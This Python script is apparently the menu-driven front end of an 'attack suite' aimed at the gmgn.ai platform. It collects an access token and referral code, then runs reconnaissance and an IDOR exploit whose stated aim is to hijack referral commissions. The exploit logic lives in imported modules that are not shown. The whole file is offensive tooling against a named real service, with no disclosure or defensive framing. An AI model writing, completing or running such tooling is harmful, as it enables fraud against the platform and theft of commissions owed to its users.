#!/usr/bin/env python3
"""
gmgn.ai Complete Attack Suite
Automated referral IDOR exploitation
"""
import asyncio
import sys
from gmgn_recon import run_recon
from gmgn_referral_exploit import run_exploit


def print_banner():
    banner = """
    ╔═══════════════════════════════════════════════════════════════╗
    ║                    gmgn.ai ATTACK SUITE                        ║
    ║                Referral IDOR Exploitation                     ║
    ╠═══════════════════════════════════════════════════════════════╣
    ║  [1] Reconnaissance - Map API endpoints                       ║
    ║  [2] IDOR Exploitation - Hijack referral commissions         ║
    ║  [3] Full Attack - Recon + Exploit                           ║
    ╚═══════════════════════════════════════════════════════════════╝
    """
    print(banner)


async def main():
    print_banner()
    
    # Get user input
    choice = input("Select attack mode [1-3]: ").strip()
    
    if choice not in ['1', '2', '3']:
        print("❌ Invalid choice")
        return
        
    access_token = input("Enter your gmgn.ai access token: ").strip()
    if not access_token:
        print("❌ Access token required")
        return
    
    if choice in ['2', '3']:
        referral_code = input("Enter your referral code: ").strip()
        if not referral_code:
            print("❌ Referral code required for exploitation")
            return
    
    print(f"\n🚀 Starting attack mode {choice}...")
    
    try:
        if choice == '1':
            # Reconnaissance only
            await run_recon(access_token)
            
        elif choice == '2':
            # Direct exploitation
            await run_exploit(access_token, referral_code)
            
        elif choice == '3':
            # Full attack - recon first, then exploit
            print("Phase 1: Reconnaissance")
            await run_recon(access_token)
            
            print("\nPhase 2: Exploitation")
            await run_exploit(access_token, referral_code)
            
    except KeyboardInterrupt:
        print("\n❌ Attack interrupted by user")
    except Exception as e:
        print(f"❌ Attack failed: {e}")
    
    print("\n✅ Attack completed. Check output files for results.")


if __name__ == "__main__":
    asyncio.run(main())